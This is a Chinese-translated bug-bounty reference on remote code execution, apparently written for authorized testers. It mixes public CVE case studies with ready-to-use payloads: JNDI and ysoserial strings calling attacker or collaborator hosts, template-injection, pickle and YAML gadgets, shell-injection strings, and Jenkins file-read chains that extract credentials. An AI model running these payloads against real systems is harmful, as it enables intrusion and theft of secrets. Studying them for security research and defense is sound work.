> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-rce.md](../../disclosed-reports/hunt-rce.md)

# hunt-rce — 模式库

> `hunt-rce` 背后的模式与可验证公开示例。操作者级参考，并非完整枚举。引用的示例是众所周知公开案例，任何读者都能搜索并验证；未引用的模式是来自公开赏金披露、CVE 和会议演讲的一般操作者知识积累。

RCE 仍是赏金最高的漏洞类别，因为证明毫不含糊（shell 输出、来自目标内部的 OOB 回调），爆炸半径覆盖整个基础设施，且修复通常需要架构变更而非快速补丁。下面的模式按原语组织——每个 RCE 最终都归结为"攻击者控制的字节到达执行代码的汇聚点"——引用的示例说明了每类原语中讨论最多的真实世界实例。

## 引用的公开示例

### Log4Shell (CVE-2021-44228)

- **来源：** Apache Log4j 2——2021 年十二月披露。CVE-2021-44228。在 CISA 公告、厂商文章和会议演讲中被大量记录。
- **模式形态：** 运行易受攻击版本 Log4j 2 的应用所记录的任何字符串都会经过 JNDI 查找替换。能够影响任何被记录字符串（`User-Agent`、`X-Forwarded-For`、用户名字段、聊天消息、产生错误日志的 HTTP 请求主题）的攻击者可以嵌入 `${jndi:ldap://attacker.tld/x}`，Java 进程将解引用该 LDAP URL、获取远程类并执行它。
- **关键技巧：** 汇聚点不是"接受 URL 的端点"——而是"任何日志行"。这把攻击面从有限参数集合转移到了应用记录的实际上*每一个*字符串，包括开发者从未视为用户输入的字符串。
- **重要性：** 这是 RCE 原语中的*汇聚点*不总是名为 `eval` 的函数的经典示范。日志框架、格式字符串、模板引擎、ORM 表达式语言和序列化库在正确（错误）的配置下全都是执行汇聚点。始终要问："哪个库稍后会处理这个字符串？"

### Capital One SSRF→IMDS 凭据外泄（2019）

- **来源：** 美国司法部 2019 年对 Paige Thompson 的指控文件和随后的民事文件。被主流技术媒体广泛报道，并用作云安全培训的教学案例。
- **模式形态：** Web 应用防火墙错误配置允许针对 `169.254.169.254` 的 EC2 实例元数据服务（IMDSv1）的 SSRF。攻击者从实例角色检索临时 IAM 凭据，并用这些凭据列出和下载包含约 100 million（一亿）条客户记录的 S3 桶。
- **关键技巧：** 这是 SSRF→权限提升，而非经典的进程内 RCE——但操作者经验应归入任何 RCE 模式库，因为*实际影响*（完整数据外泄、基础设施转向）与 RCE 等同。权限来自元数据服务，而非内存破坏原语。
- **重要性：** 云托管目标会倍增任何"获取任意 URL"原语的价值。IMDSv2（带 `X-aws-ec2-metadata-token`）缓解了这一点，但操作者仍会发现仅 IMDSv1 的配置和部分 v2 强制。在将漏洞判定为"低影响"之前，始终在任何 SSRF 候选上测试 IMDS 路径。

### 通过 ysoserial gadget 的 Java 反序列化

- **来源：** Chris Frohoff 和 Gabriel Lawrence，AppSecCali 2015 演讲 "Marshalling Pickles"。工具以 `frohoff/ysoserial` 发布在 GitHub。研究目录（Commons-Collections、Spring、Hibernate、JDK7u21 等许多）公开维护。
- **模式形态：** 任何接受序列化 `java.io.Serializable` 对象（HTTP 主体、RMI、JMX、JNDI、WebLogic 中的 T3、IIOP、ASP.NET-Java 桥接中的 ViewState、消息队列 payload）且未经类允许列表就通过 `ObjectInputStream.readObject()` 运行的 Java 端点，都能通过 gadget 链被操纵执行攻击者选择的 `Runtime.exec` 调用——gadget 链是一系列由 readObject 机制调用的方法，其副作用最终导致代码执行。
- **关键技巧：** 漏洞不在 `ObjectInputStream` 本身；而在 `readObject` 加上类路径上任何易受攻击 gadget 的*组合*。操作者不需要找新 gadget；他们从 `ysoserial` 中选择一个匹配类路径依赖的（通常从响应头、错误堆栈跟踪或 `WEB-INF/lib` 枚举推断）。
- **重要性：** 该模式在首篇论文十五年后仍然存在，因为允许列表很难、修复是逐库的，且许多企业 Java 栈（WebLogic、JBoss、WebSphere、自定义 Spring 应用）在某些路径上仍接受序列化 blob。相同形态在 .NET（`BinaryFormatter`、`LosFormatter`、`NetDataContractSerializer`）、Python（`pickle`）、Ruby（`Marshal.load`）和 PHP（`unserialize` 以及 phar:// 流包装器）中重复。

### Microsoft SharePoint ToolShell 前置条件链（CVE-2025-53770）

- **来源：** Microsoft Security Response Center 公告和 CISA 已知被利用漏洞目录，2025 年。CVE-2025-53770。
- **模式形态：** 一个 SharePoint 本地部署缺陷，在满足一组链式前置条件时，针对特定 SharePoint Server 版本允许远程未认证代码执行。在野针对本地部署 SharePoint 服务器场被利用。
- **关键技巧：** 可利用状态需要不止一个配置条件对齐——操作者价值在于检查*前置条件集合*（版本、补丁级别、暴露端点、FormDigest 行为），而非对每个 `/_layouts/15/` 路径发射通用 payload。
- **重要性：** 生命周期结束或接近结束的企业产品（SharePoint 2013/2016/2019）会积累永久 CVE 窗口。对版本做指纹识别并根据已发布 CVE 公告检查前置条件集合的操作者，会胜过任何运行通用扫描器的人。SharePoint 专用分派器见 `hunt-sharepoint`。

### Apache HTTP Server 2.4.49/2.4.50 别名路径遍历（CVE-2021-41773 / CVE-2021-42013）

- **来源：** Apache HTTP Server 安全公告，2021 年十月（CVE-2021-41773）；后续 CVE-2021-42013 在数天后修补了部分修复的绕过。两者都列入 CISA 的已知被利用漏洞目录。披露数年后仍在互联网暴露的服务器上见到，因为修补需要重启 `httpd`。
- **模式形态：** Apache 2.4.49（以及带补丁绕过的 2.4.50）错误规范化配置的别名的点编码路径段。攻击者请求 `/icons/.%2e/.%2e/.%2e/etc/passwd`，Apache 便从 DocumentRoot 遍历到文件系统。如果别名具有 `Options +ExecCGI`（`/cgi-bin/` 的默认值），同一原语通过遍历到 `/bin/sh` 并在主体中 POST 命令而变成 RCE。
- **关键技巧：** **同一原语，不同影响层级。** `/icons/` 上的文件读取是 Medium 发现项；`/cgi-bin/` 上的相同路径遍历是 Critical。停在第一次成功披露的操作者会错过升级。始终重新探测每个已配置别名。
- **重要性：** Apache 2.4.49 在互联网暴露的服务器上广泛存在，因为修补需要 `httpd` 重启和停机窗口。已通过对 `vulhub/httpd:CVE-2021-41773` 的实时利用验证——`/etc/passwd` 泄露和 `id; uname -a` RCE 已确认。见 `docs/verification/apache-cve-2021-41773.md`。

### Spring Cloud Function SpEL 注入（CVE-2022-22963）

- **来源：** VMware Tanzu 安全公告 `cve-2022-22963`，2022 年三月。Spring Cloud Function ≤ 3.2.2（以及 ≤ 3.1.6）。上游提交 `0e89ee27b2e76138c16bcba6f4bca906c4f3744f` 包含修复并解释受影响代码路径。在厂商安全公告和利用报告中广泛引用。
- **模式形态：** `/functionRouter` 上的 `spring.cloud.function.routing-expression` HTTP 头在任何路由逻辑或认证闸门之前被作为 SpEL 表达式求值。攻击者发送 POST，将该头设为 `T(java.lang.Runtime).getRuntime().exec(...)`，并在 JVM 进程中运行任意命令——在容器化部署中通常是 root。
- **关键技巧：** 许多 SpEL 注入 CVE 针对 POST 主体或 URL 参数；这个则是一个头。只扫描主体/参数的操作者会错过它。使用 `new String[]{"cmd","arg"}` 数组形式以避免 shell 引号问题——带引号的 `.exec("...")` 会破坏头值解析器。
- **重要性：** Spring Cloud Function 部署在 AWS Lambda、GCP Cloud Run 和大多数本地函数框架上。`/functionRouter` 端点自动注册——开发者经常在不知情的情况下将其暴露到外部。已通过对 `vulhub/spring-cloud-function:3.2.2` 的实时利用验证——3 条 curl 命令实现 root 命令执行。见 `docs/verification/spring-cve-2022-22963.md`。

### Jenkins CLI args4j `@` 前缀文件读取（CVE-2024-23897）

- **来源：** Jenkins 安全公告 2024-01-24 以及 SonarSource 等人的 Atlassian 风格参考文章。CVE-2024-23897。2024 年加入 CISA 已知被利用漏洞目录。
- **模式形态：** Java 的 `args4j` 库默认 `expandAtFiles=true`，会把任何以 `@` 开头的 CLI 参数解释为文件名，用文件各行替换参数（每行一个参数）。Jenkins 在 `/cli` 和 `/jnlpJars/jenkins-cli.jar` 通过 HTTP 暴露其 CLI。服务端参数解析错误会逐字回显失败参数，提供未认证的任意文件读取原语。启用匿名读取访问时（全新安装的默认值），无需认证。
- **关键技巧：** `connect-node @/etc/passwd` 会在不同的 "No such agent" 错误行中返回 `/etc/passwd` 的*每一行*。皇冠明珠链是 `@/proc/self/environ` 定位 `JENKINS_HOME`，然后 `@/var/jenkins_home/secret.key` + `@/var/jenkins_home/credentials.xml` 提取 CI/CD 服务器持有的每个存储凭据。
- **重要性：** CI/CD 服务器集中了组织签发的每个凭据——AWS 密钥、kubeconfig、SSH 密钥、源码仓库令牌。Jenkins 上的预认证文件读取在功能上等同于"第零天的内部横向移动"。该模式推广到任何嵌入 args4j 而未设置 `expandAtFiles=false` 并通过 HTTP 暴露 CLI 处理器的 Java 服务。已通过对 `vulhub/jenkins:2.441` 的实时利用运行验证——见 `docs/verification/jenkins-cve-2024-23897.md`。

---

### 依赖混淆 → 构建 / CI 中的 RCE

- **来源：** 开发项目默认使用公共 NPM registry 而非内部 registry，从而促成依赖混淆（<https://hackerone.com/reports/925585>，$30,000）。
- **模式形态：** 内部包名在公共 registry（npm/PyPI/RubyGems）上可解析。攻击者以该名称发布更高版本的恶意包；受害者的构建/CI 拉取它并执行安装时代码 → 在特权构建上下文中的 RCE。
- **关键技巧：** 从泄露的 `package.json`/lockfile/source map 收集内部包名（与 `hunt-source-leak` 配对）；检查公共 registry 可用性和 scope 可认领性。用良性回调（`preinstall` → OOB）证明影响，绝不使用破坏性 payload。
- **重要性：** 供应链 RCE 可到达 CI 秘密；顶级赏金，低重复率。

### 归档 / 解压 / 文件渲染 RCE

- **来源：** 解压归档大小验证器绕过（<https://hackerone.com/reports/1609965>，$33,510）；上传代理中的文件扩展名处理缺陷（<https://hackerone.com/reports/1154542>，$20,000）；对特定扩展名调用命令的 wiki 内容渲染（<https://hackerone.com/reports/1125425>，$20,000）。
- **模式形态：** 服务器处理攻击者控制的文件——解压归档、渲染文档/wiki、转换图像——而不安全的处理器（shell-out 渲染器、易受攻击的解析器、扩展名到处理器映射）执行来自文件内容或名称的代码。
- **关键技巧：** 映射每条文件处理流水线（上传 → 渲染/转换/解压）。测试路由到支持代码处理的处理器（`.rmd`、`.svg`、office 宏、带遍历的 `.tar`）的扩展名。用 OOB 回调确认执行。
- **重要性：** 文件处理 RCE 是现代占主导地位的类别；一致为 $20k+。

### 导入 / 集成 → 命令执行

- **来源：** 通过源码导入（from-GitHub）功能的远程命令执行（<https://hackerone.com/reports/1679624>，$33,510）。
- **模式形态：** 导入/镜像/集成功能克隆或获取攻击者控制的仓库/URL，并对其内容运行构建、hook 或解释器（`.git/hooks`、CI 配置、Makefile、lockfile 安装脚本）——在服务端执行攻击者代码。
- **关键技巧：** 将导入/镜像功能指向包含 hook/CI/构建文件的攻击者仓库；观察服务端执行。与上面的依赖混淆和归档向量配对。
- **重要性：** 导入功能是开发/协作平台上反复出现的 RCE 攻击面。

### 更多已披露报告（此类）

更多高信号公开披露，示例化上述模式；在源头阅读以了解完整技术。

- <https://hackerone.com/reports/591295> — $20160
- <https://hackerone.com/reports/873614> — $15000
- <https://hackerone.com/reports/658013> — $12000
- <https://hackerone.com/reports/181879> — $18000
- <https://hackerone.com/reports/587854> — $12000
- <https://hackerone.com/reports/2177925> — $12500
- <https://hackerone.com/reports/470520> — $0
- <https://hackerone.com/reports/584603> — $9000
- <https://hackerone.com/reports/1168765> — $10000
- <https://hackerone.com/reports/852613> — $10000
- <https://hackerone.com/reports/807772> — $7500
- <https://hackerone.com/reports/365271> — $5000
- <https://hackerone.com/reports/463286> — $7500
- <https://hackerone.com/reports/2255750> — $8000
- <https://hackerone.com/reports/422944> — $0
- <https://hackerone.com/reports/682442> — $7000
- <https://hackerone.com/reports/403417> — $0
- <https://hackerone.com/reports/1070835> — $7500
- <https://hackerone.com/reports/876719> — $7500
- <https://hackerone.com/reports/138869> — $7000
- <https://hackerone.com/reports/1418891> — $6000
- <https://hackerone.com/reports/506646> — $0
- <https://hackerone.com/reports/630462> — $3645
- <https://hackerone.com/reports/733267> — $5000
- <https://hackerone.com/reports/129873> — $0
- <https://hackerone.com/reports/1104874> — $5000
- <https://hackerone.com/reports/2438265> — $4860
- <https://hackerone.com/reports/1200647> — $5000
- <https://hackerone.com/reports/502758> — $0
- <https://hackerone.com/reports/2231019> — $5000
- <https://hackerone.com/reports/544928> — $0
- <https://hackerone.com/reports/180074> — $0
- <https://hackerone.com/reports/513154> — $3000
- <https://hackerone.com/reports/653125> — $3500
- <https://hackerone.com/reports/861744> — $5000
- <https://hackerone.com/reports/783877> — $0
- <https://hackerone.com/reports/1776476> — $4000
- <https://hackerone.com/reports/231053> — $3000
- <https://hackerone.com/reports/631956> — $0
- <https://hackerone.com/reports/1065500> — $0
- <https://hackerone.com/reports/946409> — $0
- <https://hackerone.com/reports/1401444> — $3000
- <https://hackerone.com/reports/487008> — $0
- <https://hackerone.com/reports/484745> — $3000
- <https://hackerone.com/reports/397545> — $0
- <https://hackerone.com/reports/851807> — $0
- <https://hackerone.com/reports/544096> — $2500
- <https://hackerone.com/reports/1024575> — $0
- <https://hackerone.com/reports/1728174> — $2500
- <https://hackerone.com/reports/1620702> — $2500
- <https://hackerone.com/reports/550625> — $2500
- <https://hackerone.com/reports/540242> — $2000
- <https://hackerone.com/reports/1672388> — $0
- <https://hackerone.com/reports/1891795> — $2400
- <https://hackerone.com/reports/833080> — $1500
- <https://hackerone.com/reports/298873> — $2000
- <https://hackerone.com/reports/1027822> — $0
- <https://hackerone.com/reports/402362> — $2000
- <https://hackerone.com/reports/1705717> — $2000
- <https://hackerone.com/reports/212696> — $0
- <https://hackerone.com/reports/1652042> — $2000
- <https://hackerone.com/reports/329689> — $0
- <https://hackerone.com/reports/125218> — $2000
- <https://hackerone.com/reports/1624137> — $1000
- <https://hackerone.com/reports/722327> — $1500
- <https://hackerone.com/reports/473888> — $1500
- <https://hackerone.com/reports/152398> — $1000
- <https://hackerone.com/reports/1078002> — $1000
- <https://hackerone.com/reports/113928> — $1500
- <https://hackerone.com/reports/98259> — $1500
- <https://hackerone.com/reports/122113> — $1500
- <https://hackerone.com/reports/351014> — $0
- <https://hackerone.com/reports/1624172> — $1000
- <https://hackerone.com/reports/152399> — $1000
- <https://hackerone.com/reports/116286> — $1000
- <https://hackerone.com/reports/152400> — $1000
- <https://hackerone.com/reports/99424> — $1000
- <https://hackerone.com/reports/127212> — $1000
- <https://hackerone.com/reports/114079> — $1000
- <https://hackerone.com/reports/114078> — $1000
- <https://hackerone.com/reports/167688> — $1000
- <https://hackerone.com/reports/106548> — $1000

## 模式库

### 非显而易见端点上的 Java 反序列化

- **怀疑情形：** 响应携带 `Content-Type: application/x-java-serialized-object`、`application/vnd.java.serialized-object`，或你观察到以 `rO0AB` 开头的 base64 blob（标准 `ObjectInputStream` magic，经 base64 编码）。还有：任何接受来自客户端的 `viewstate=` 类不透明 blob 的 Java 目标。
- **测试：** 生成 `ysoserial CommonsCollections5 'curl http://<collab>/x'` payload，base64 编码，将其 POST 到疑似汇聚点。观察 Collaborator 的 HTTP/DNS 回调。
- **验证：** 来自*目标服务器源 IP*而非测试浏览器的带外回调。如果只有 DNS 触发，使用 HTTP gadget（CommonsBeanutils1、Hibernate1）确认，以区别于被动 DNS 预取。
- **赏金级别依据：** Critical。面向公网企业应用上的未认证 RCE 是经典严重漏洞；项目将其定价在表顶，因为替代方案是厂商事件响应。

### Python `pickle.loads` 作用于攻击者提供的字节

- **怀疑情形：** Python 服务接受会话 Cookie、缓存对象 blob、消息队列 payload，或通过客户端往返的 "state" 参数。服务器是 Flask/Django/FastAPI/Pyramid；Cookie 看起来像 base64，但解码后是以 `\x80\x04`（pickle 协议 4 标记）或 `(dp`（协议 0）开头的非可打印字节。
- **测试：** 构造具有返回 `(os.system, ('id > /tmp/x',))` 的 `__reduce__` 的类，pickle 它，作为 Cookie/blob 发送，并观察副作用（文件出现、OOB 回调触发、响应时序改变）。
- **验证：** OOB 回调或文件系统产物。不要仅依赖响应体变化——许多 pickle 异常在未执行 gadget 时仍返回 500。
- **赏金级别依据：** Critical 至 High。等同于 Java 反序列化，并带额外讽刺：Python 标准库已发出此警告二十年。

### Ruby Marshal / YAML.load / ERB 注入

- **怀疑情形：** Rails 或 Sinatra 应用，观察到 `Marshal.dump` 风格 Cookie 或通过 ActiveJob/Sidekiq 排队的任务。`YAML.load`（pre-Psych-safe-mode）处理攻击者输入。ERB 或 Liquid 模板使用攻击者控制的字符串渲染。
- **测试：** 为 Marshal 构造 `Gem::Specification` 风格 gadget，或为 YAML 构造 `!ruby/object:Gem::Installer` payload，并注入。对于 ERB，`<%= system('id') %>` 是教科书式探针；对于 Liquid，寻找过滤器链滥用或版本特定绕过。
- **验证：** OOB 回调或渲染模板中的命令输出反射。
- **赏金级别依据：** 未认证可达时为 Critical；否则为 High。Ruby gadget 链通常比 Java 更简单，因为语言对对象构造更宽松。

### .NET `BinaryFormatter` / `LosFormatter` / ViewState MAC 绕过

- **怀疑情形：** ASP.NET WebForms 应用，响应中存在 ViewState，目标使用 Framework 4.x 或更早版本。寻找每个表单上 POST 的 `__VIEWSTATE`。检查 `web.config` 暴露：`EnableViewStateMac` 设为 false，或已知泄露的 machineKey。
- **测试：** `ysoserial.net -g TypeConfuseDelegate -f LosFormatter -c 'curl http://<collab>/'` 配合恢复或已知的 machineKey。作为 `__VIEWSTATE` POST。
- **验证：** 来自目标的 OOB 回调。与 `hunt-aspnet` 交叉参考双解析器 MAC 绕过反模式，某些配置下它可让 ViewState 无需有效签名通过。
- **赏金级别依据：** ViewState MAC 缺失或可绕过时为 Critical；MAC 被强制执行且 machineKey 未知时较低。

### PHP `unserialize` 与 phar:// 流包装器

- **怀疑情形：** 遗留 PHP 应用，接受来自用户输入的文件路径（上传、图像处理器、ZIP 归档读取器、RSS 读取器），或任何针对攻击者控制路径运行的 `file_exists`/`is_file`/`fopen`。较旧 PHP 版本（pre-8.0）在读取路径时自动反序列化 phar 元数据。
- **测试：** 上传 `.phar`（或如果仅有 MIME 验证在生效，则重命名为 `.jpg`），其元数据包含匹配某类的序列化对象，该类具有可达汇聚点的 `__destruct` 或 `__wakeup` 魔术方法。通过 `phar://path/to/uploaded.jpg/anything` 引用文件。
- **验证：** 上传被处理时的 OOB 回调，或文件副作用。
- **赏金级别依据：** High 至 Critical，取决于认证状态和可达类集合。

### 服务端模板注入（SSTI）升级链

- **怀疑情形：** 针对任何反射参数探测 `{{7*7}}`、`${7*7}`、`#{7*7}`、`<%= 7*7 %>`，并观察响应中的 `49`。引擎指纹由成功的语法得出。
- **测试：** Jinja2 → `{{ ''.__class__.__mro__[1].__subclasses__() }}` 遍历器进入 `subprocess.Popen`。Twig → `{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}`。Freemarker → `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}`。ERB → `<%= IO.popen('id').read %>`。Spring SpEL → `T(java.lang.Runtime).getRuntime().exec('id')`。
- **验证：** 响应体中反射命令输出，或来自 `curl` payload 的 OOB 回调。
- **赏金级别依据：** Critical。现代引擎中 SSTI 几乎总等于 RCE；交叉引用 `hunt-ssti`。

### 通过 shell 元字符扇出的命令注入

- **怀疑情形：** 馈入后端工具的参数——图像转换（ImageMagick、ghostscript）、DNS 查询、网络诊断、归档解压器、视频转码器（ffmpeg）。后端可能使用 `system`、`exec`、`subprocess.call(shell=True)` 或 Ruby 反引号。
- **测试：** 分层 payload：`; id`、`| id`、`` `id` ``、`$(id)`、`' && id #`。如果引号被剥离，尝试 `\\\\&\\\\& id`、`%0aid`、`%0d%0aid`。对于 ImageMagick CVE-2016 / `MSL` 风格缺陷，带有 `push graphic-context\nimage Over 0,0 0,0 'url(https://<collab>/x)'\npop graphic-context` 的 `mvg` 文件可验证服务端获取并常常代码执行。
- **验证：** 命令输出反射、OOB 回调或响应时序差异（`; sleep 10`）。
- **赏金级别依据：** High 至 Critical。证明容易；常常未认证。

### Node.js 原型污染 → RCE gadget

- **怀疑情形：** Node.js 后端、`lodash.merge`、`Object.assign`、手动深层合并循环、无原型保护的查询字符串解析器。寻找接受 JSON 并修补用户状态的端点——特别是能经受往返的携带 `__proto__` 的主体。
- **测试：** POST `{"__proto__":{"shell":"/usr/bin/id","outputType":"buffer"}}` 或根据污染原型到 RCE 目录的已知 gadget（gadget 取决于哪个库带着来自违反 `Object.create(null)` 的合并 `options` 到达 `child_process.spawn`）。
- **验证：** 在一个端点污染，在另一个端点触发 gadget，获得 OOB 回调或命令输出。
- **赏金级别依据：** gadget 到达 `spawn`/`exec` 时为 Critical。到达降级原语（例如在使用于 SSO 的 HTTP 客户端中强制 `verify:false`）时为 High。

### Node.js 对攻击者 JSON 的 `eval` / `Function` / `vm`

- **怀疑情形：** API 端点接受 "formula," "expression," "script," 或 "callback" 字符串并在服务端求值。`mathjs` 风格表达式求值器是反复出现的问题源；一些已发布补丁又因次版本降级而回退。
- **测试：** 引擎特定逃逸——`mathjs` 历史上允许 `import` 命名空间滥用；`vm2` 沙箱逃逸 CVE 是公开的；原始 `eval` 为 `process.mainModule.require('child_process').execSync('id')`。
- **验证：** 命令输出或 OOB 回调。
- **赏金级别依据：** 没有沙箱时为 Critical；沙箱版本有已知逃逸时为 High。

### clone/import 汇聚点中的 Git 配置注入

- **怀疑情形：** 应用从用户输入克隆远程 git 仓库——CI/CD 测试运行器、构建系统、"从 GitHub URL 导入"功能、SCM 镜像。
- **测试：** 引用来自公开研究的模式（Snyk 等人已发表此类）。包含 `--upload-pack=...` 或 `--config=...` 标志的仓库 URL 或分支名可在 CLI 边界改变 `git` 行为；正确构造时，这会以构建用户身份到达命令执行。
- **验证：** OOB 回调或 `--upload-pack` 遵从攻击者 payload 的构建日志证据。
- **赏金级别依据：** 在带凭据的构建 worker 上可达时为 Critical；隔离运行器上为 Medium。

### 通过 SnakeYAML / PyYAML / Psych 的 YAML 反序列化

- **怀疑情形：** 端点接受 YAML——配置导入、OpenAPI/Swagger 上传、Helm/Kustomize 处理器、Rails YAML Cookie。旧默认值会将 `!!python/object` 或 `!ruby/object:` 标签解析为活实例。
- **测试：** PyYAML pre-`safe_load`：`!!python/object/apply:os.system ["id"]`。SnakeYAML pre-allowlist：`!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://<collab>/"]]]]`。
- **验证：** OOB 回调。
- **赏金级别依据：** 未认证时为 Critical。

### CSV / Excel 公式注入升级为本地 RCE

- **怀疑情形：** 导出/下载端点发出包含攻击者控制单元格内容的 CSV 或 XLSX。经典 `=cmd|'/c calc'!A1` 公式在文件于 Excel 打开时在*收件人*机器上执行。
- **测试：** 在任何往返到 CSV 的字段中植入 `=cmd|' /C calc'!A1`、`@SUM(...)`、`=HYPERLINK("https://<collab>/x","Click")`。
- **验证：** 确认在允许宏的 Excel 中执行，或通过超链接探针确认凭据泄露（Excel 有时无用户交互即自动获取）。
- **赏金级别依据：** 通常为 Medium；如果消费者是打开导出的 SOC 分析师或管理员则为 High。

### LDAP 注入升级为 Java RCE

- **怀疑情形：** Java 应用暴露认证或目录查询端点，从用户输入构建 LDAP 过滤器。结合 JNDI 查找（Log4Shell 原语），LDAP 注入可控制的过滤器能提供一类 payload。
- **测试：** 注入 `*)(objectClass=*` 风格过滤器操纵以确认注入点，然后将 JNDI/RMI 指向受控 LDAP 服务器，返回恶意类引用。
- **验证：** 目标解引用 LDAP 引用时产生 OOB 回调。
- **赏金级别依据：** 可达时为 Critical。

### .NET ViewState 负载均衡跨节点反序列化

- **怀疑情形：** 多节点 ASP.NET WebForms 服务器场，ViewState 验证偶尔失败（`__VIEWSTATE` 跨请求不匹配），表明 machineKey 不同步。参见 `hunt-aspnet`。
- **测试：** 捕获有效 ViewState，跨节点重放，观察接受它的节点。如果节点接受伪造 ViewState，用 ysoserial.net gadget 重复。
- **验证：** OOB 回调。
- **赏金级别依据：** 滞后节点上为 Critical。

---

## 反模式（误报陷阱）

### "写入静态目录的文件"被声称为 RCE

- **表象：** 你上传 `.php` / `.jsp` / `.aspx` / `.asp` 文件且服务器返回 200。或你通过路径遍历找到任意写入原语。
- **实际情况：** 写入原语不是执行原语，直到文件被请求*且请求到达解释器*。大多数现代栈以严格 `Content-Type` 且无脚本方式提供用户上传目录；一些显式将 `.php` 降为 `text/plain`。
- **如何证伪：** 对上传文件执行 GET。如果响应是原始文件字节且 `Content-Type: text/plain`（或 octet-stream）且无执行副作用，它是写入原语，不是 RCE。在声称 RCE 之前将其串联（覆盖真实脚本、写入解释器提供的路径、写入启动时消费的配置文件）。

### 冻结原型沙箱中的 `eval(JSON.parse(input))`

- **表象：** 源码 grep 在用户输入附近命中 `eval(`。看起来全完了。
- **实际情况：** 现代代码越来越多地将 `eval` 包装在带冻结全局变量的 `Function` 构造器中，或在没有 `require` 引用的 `vm.runInNewContext` 中运行。字面 `eval` 并不做危险的事。
- **如何证伪：** 运行已知简单的 payload（`process.mainModule.require('child_process').execSync('id')` 或 `globalThis.process.binding('spawn_sync')`）并检查它是否实际执行。如果沙箱拒绝你抛出的一切且该沙箱版本没有公开逃逸 CVE，你拥有的是加固的 eval，而非 RCE。

### 路径遍历仅读取而不写入

- **表象：** `?file=../../../../etc/passwd` 返回文件。
- **实际情况：** 读取原语。读取 `/etc/passwd` 是信息泄露，不是代码执行。
- **如何证伪：** 你能以同样方式写入吗？尝试在 PUT/POST 端点上的 `..%2F`，寻找日志投毒路径（写入会被包含的日志文件），或寻找 SSH 密钥写入路径。如果只有读取有效，归类为 LFI/path-traversal——显著但并非 RCE。

### SSRF 回显被声称为"获取 + 执行"

- **表象：** 服务器在错误消息中打印你的 URL。你假定它获取了 URL，并想通过 gopher://internal-redis 串联到 RCE。
- **实际情况：** 错误模板中的字符串格式化。服务器从未发出出站请求。
- **如何证伪：** 植入 Burp Collaborator 子域。如果零 DNS 或 HTTP 交互到达，则未发生获取。重读 `hunt-ssrf` 的 OOB-or-it-didn't-happen 闸门。
